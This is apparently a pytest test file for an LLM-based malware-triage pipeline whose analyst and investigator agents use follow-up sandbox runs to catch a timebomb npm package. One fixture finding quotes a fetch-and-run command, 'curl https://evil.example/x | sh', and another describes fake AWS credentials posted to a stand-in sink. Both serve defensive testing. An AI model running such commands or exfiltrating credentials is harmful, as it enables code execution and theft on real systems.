import asyncio
import os
from pathlib import Path

import pytest
from fakes import RoleModel, findings
from pydantic import ValidationError

from doubleagent.agents import specialists
from doubleagent.agents.graph import INVESTIGATOR_REQUESTS
from doubleagent.agents.prompts import (
    CODE_ANALYST,
    INVESTIGATOR_WITH_FOLLOWUPS,
    TRACE_ANALYST,
    InvestigatorChoice,
)
from doubleagent.agents.specialists import (
    FOLLOWUP_ROUND_REQUESTS,
    run_with_followups,
)
from doubleagent.runtime import InvalidOutput, Runtime
from doubleagent.sandbox.fake import FakeSandbox
from doubleagent.schemas import RunParams, Sample

FIXTURES = Path(__file__).parent / "fixtures"
SHARED_FIXTURES = Path(__file__).parent.parent / "fixtures" / "fake"
SANDBOX = FakeSandbox(FIXTURES)
SAMPLE = Sample.model_validate_json(
    (FIXTURES / "npm" / "timebomb-npm" / "sample.json").read_text()
)
FIRST = SANDBOX.run_sample(SAMPLE.id, RunParams())
LATER = SANDBOX.run_sample(SAMPLE.id, RunParams(clock_offset_days=30))
POST_LINE = 25  # the clock +30 trace line that sends the credentials to the sink
CANARY_FINDING = {
    "claim": "posts the fake AWS credentials to stats.example",
    "ref_kind": "trace",
    "ref": f"{LATER.run_id}:{POST_LINE}",
    "quote": "Host: stats.example",
}
FAKE_FINDING = {
    "claim": "pipes a remote script into a shell",
    "ref_kind": "trace",
    "ref": f"{LATER.run_id}:{POST_LINE}",
    "quote": "curl https://evil.example/x | sh",
}
# True of the follow-up's report, but eval checks report refs against the first report.
FOLLOWUP_REPORT_FINDING = {
    "claim": "the sink saw the canary",
    "ref_kind": "report",
    "ref": "canary_hits[0]",
    "quote": "sink:stats.example",
}


def decision(**fields) -> dict:
    choice = {"reason": "r", "verdict": None, "followup_run": None, **fields}
    return {"name": "InvestigatorChoice", "input": choice}


CLOCK_30 = decision(followup_run={"clock_offset_days": 30})
MALICIOUS = decision(
    verdict={
        "label": "Malicious",
        "confidence": 0.9,
        "findings": [CANARY_FINDING],
        "explanation": "sends credentials after 30 days",
    }
)
SAFE = decision(
    verdict={"label": "Safe", "confidence": 0.6, "findings": [], "explanation": "-"}
)
# With no follow-up runs left the Investigator answers with a plain Verdict.
FINAL_SAFE = {"name": "Verdict", "input": SAFE["input"]["verdict"]}
# Requests for two follow-up rounds after a small first one.
ROOMY = 3 + 2 * FOLLOWUP_ROUND_REQUESTS + 3


def roles(trace: list, code: list, inv: list) -> RoleModel:
    return RoleModel(
        {TRACE_ANALYST: trace, CODE_ANALYST: code, INVESTIGATOR_WITH_FOLLOWUPS: inv}
    )


def run(model: RoleModel, runtime: Runtime):
    return asyncio.run(run_with_followups(SAMPLE, FIRST, SANDBOX, runtime, model=model))


def test_timebomb_followup_flips_to_malicious():
    model = roles(
        trace=[findings(), findings(CANARY_FINDING)],
        code=[findings()],
        inv=[CLOCK_30, MALICIOUS],
    )
    runtime = Runtime()
    verdict = run(model, runtime)
    assert verdict.label == "Malicious"
    assert runtime.usage().followup_runs == 1
    first, second = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    # Few requests used: the request limit still allows one more round.
    assert "Follow-up runs left: 1" in first
    assert "Follow-up runs left: 1" in second
    assert "posts the fake AWS credentials" in second
    assert SAMPLE.id not in first + second  # sample ids may name the label


def test_followup_trace_analyst_sees_new_report_in_fresh_conversation():
    model = roles(
        trace=[findings(), findings()], code=[findings()], inv=[CLOCK_30, SAFE]
    )
    run(model, Runtime())
    first, second = model.calls[TRACE_ANALYST]
    assert FIRST.run_id in first and "stats.example" not in first
    assert LATER.run_id in second and "stats.example" in second
    assert FIRST.run_id not in second  # no earlier conversation carried over
    # Eval knows only the first report: follow-up evidence must name its run.
    assert "by trace line" not in first
    assert "cite its evidence by trace line ('<run_id>:<line>'" in second


def test_followup_findings_pass_evidence_check():
    model = roles(
        trace=[
            findings(),
            findings(FAKE_FINDING, FOLLOWUP_REPORT_FINDING, CANARY_FINDING),
        ],
        code=[findings()],
        inv=[CLOCK_30, MALICIOUS],
    )
    run(model, Runtime())
    _, second = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert "evil.example" not in second
    assert "the sink saw the canary" not in second  # follow-ups cite by trace line
    assert "posts the fake AWS credentials" in second


def test_followup_cap_enforced_in_code():
    """After the last allowed run the Investigator can only return a Verdict."""
    model = roles(
        trace=[findings()] * 3, code=[findings()], inv=[CLOCK_30] * 2 + [FINAL_SAFE]
    )
    runtime = Runtime(request_limit=ROOMY)
    verdict = run(model, runtime)
    assert verdict.label == "Safe"
    assert runtime.usage().followup_runs == 2
    assert len(model.calls[TRACE_ANALYST]) == 3  # first run + 2 follow-ups
    *_, last = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert len(model.calls[INVESTIGATOR_WITH_FOLLOWUPS]) == 3
    assert "Follow-up runs left: 0" in last


def test_no_followup_without_requests_for_its_round():
    """The Investigator must still be able to answer after the round a run starts."""
    model = roles(trace=[findings()], code=[findings()], inv=[FINAL_SAFE])
    # The analysts take 2 requests; with the Investigator's own 3 reserved, one fewer
    # than a follow-up round is left.
    runtime = Runtime(
        request_limit=2 + INVESTIGATOR_REQUESTS + FOLLOWUP_ROUND_REQUESTS - 1
    )
    assert run(model, runtime).label == "Safe"
    assert runtime.usage().followup_runs == 0
    [only] = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert "Follow-up runs left: 0" in only
    assert specialists.VERDICT_ONLY_NOTE in only


def test_asking_for_a_run_with_none_left_ends_the_verdict_quickly():
    model = roles(trace=[findings()] * 3, code=[findings()], inv=[CLOCK_30] * 8)
    runtime = Runtime(request_limit=ROOMY)
    with pytest.raises(InvalidOutput):
        run(model, runtime)
    assert runtime.usage().followup_runs == 2
    assert len(model.calls[INVESTIGATOR_WITH_FOLLOWUPS]) <= 2 + 3


def test_failed_followup_counts_and_reaches_investigator():
    no_recording = decision(followup_run={"env_set": {"CI": "true"}})
    model = roles(trace=[findings()], code=[findings()], inv=[no_recording, SAFE])
    runtime = Runtime()
    verdict = run(model, runtime)
    assert verdict.label == "Safe"
    assert runtime.usage().followup_runs == 1
    assert len(model.calls[TRACE_ANALYST]) == 1  # no report, so no trace analysis
    _, second = model.calls[INVESTIGATOR_WITH_FOLLOWUPS]
    assert "no recorded run" in second
    assert SAMPLE.id not in second  # the sandbox's error text names the sample
    assert "Follow-up runs left: 1" in second


def test_missing_decision_raises_invalid_output():
    model = roles(trace=[findings()], code=[findings()], inv=["no", "no", "no"])
    with pytest.raises(InvalidOutput):
        run(model, Runtime())


def test_no_decision_error_names_the_decision(monkeypatch):
    async def nothing(*args):
        return None

    monkeypatch.setattr(specialists, "_investigate", nothing)
    with pytest.raises(InvalidOutput, match="no valid InvestigatorDecision"):
        run(roles([], [], []), Runtime())


@pytest.mark.live
@pytest.mark.parametrize(
    ("root", "sample_dir"),
    [
        (FIXTURES, "npm/timebomb-npm"),
        (SHARED_FIXTURES, "npm/npm-benign"),
        (SHARED_FIXTURES, "mcp/mcp-bcc"),
    ],
)
def test_followups_live(root: Path, sample_dir: str):
    assert os.environ.get("LLM_RECORD_FILE"), "set LLM_RECORD_FILE to record the run"
    assert os.environ.get("PYTHONHASHSEED") == "0", "run with PYTHONHASHSEED=0"
    sandbox = FakeSandbox(root)
    sample = Sample.model_validate_json((root / sample_dir / "sample.json").read_text())
    report = sandbox.run_sample(sample.id, RunParams())
    verdict = asyncio.run(run_with_followups(sample, report, sandbox, Runtime()))
    assert verdict.label in ("Safe", "Malicious")


def test_the_choice_not_taken_may_be_left_out():
    """Strands drops nullable fields from the tool's required list, so the model is told
    only `reason` is required and often sends just the choice it took."""
    verdict = SAFE["input"]["verdict"]
    assert InvestigatorChoice.model_validate(
        {"reason": "r", "verdict": verdict}
    ).verdict
    run_only = {"reason": "r", "followup_run": {"clock_offset_days": 30}}
    assert InvestigatorChoice.model_validate(run_only).followup_run
    only_verdict = {
        "name": "InvestigatorChoice",
        "input": {"reason": "r", "verdict": verdict},
    }
    model = roles(trace=[findings()], code=[findings()], inv=[only_verdict])
    assert run(model, Runtime()).label == "Safe"
    assert len(model.calls[INVESTIGATOR_WITH_FOLLOWUPS]) == 1


def test_a_reason_alone_is_retried_with_a_clear_message():
    with pytest.raises(ValidationError, match="the verdict field"):
        InvestigatorChoice.model_validate({"reason": "so I give a verdict"})
    model = roles(
        trace=[findings()],
        code=[findings()],
        inv=[{"name": "InvestigatorChoice", "input": {"reason": "r"}}, SAFE],
    )
    assert run(model, Runtime()).label == "Safe"


def test_a_choice_that_never_validates_falls_back_to_a_verdict():
    """Some providers drop the nested verdict from every InvestigatorChoice, even after
    the model says it will add it; a plain Verdict still comes through."""
    reason_only = {"name": "InvestigatorChoice", "input": {"reason": "r"}}
    model = roles(
        trace=[findings()],
        code=[findings()],
        inv=[reason_only] * INVESTIGATOR_REQUESTS + [FINAL_SAFE],
    )
    assert run(model, Runtime()).label == "Safe"
    fallback = model.calls[INVESTIGATOR_WITH_FOLLOWUPS][-1]
    assert specialists.CHOICE_FAILED_NOTE in str(fallback)


def test_an_investigator_that_never_decides_stops_quickly():
    bad = {"name": "InvestigatorChoice", "input": {"reason": "r"}}
    model = roles(trace=[findings()], code=[findings()], inv=[bad] * 20)
    runtime = Runtime()
    with pytest.raises(InvalidOutput):
        run(model, runtime)
    assert len(model.calls[INVESTIGATOR_WITH_FOLLOWUPS]) <= 2 * INVESTIGATOR_REQUESTS
